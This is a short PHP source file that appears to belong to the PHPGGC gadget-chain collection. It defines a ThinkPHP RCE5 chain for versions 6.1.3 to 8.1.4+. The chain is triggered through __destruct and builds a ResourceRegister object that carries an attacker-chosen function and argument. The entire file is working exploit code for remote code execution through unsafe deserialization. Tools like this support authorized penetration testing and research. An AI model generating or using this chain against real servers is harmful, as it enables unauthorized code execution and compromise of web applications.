<?php

namespace GadgetChain\ThinkPHP;

class RCE5 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
    public static $version = '6.1.3 <= 8.1.4+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'The function is called a second time with the string "database.connections".
    The parameter must not be numeric.';

    public function generate(array $parameters)
    {
        return new \think\route\ResourceRegister(
            $parameters['function'],
            $parameters['parameter']
        );
    }
}
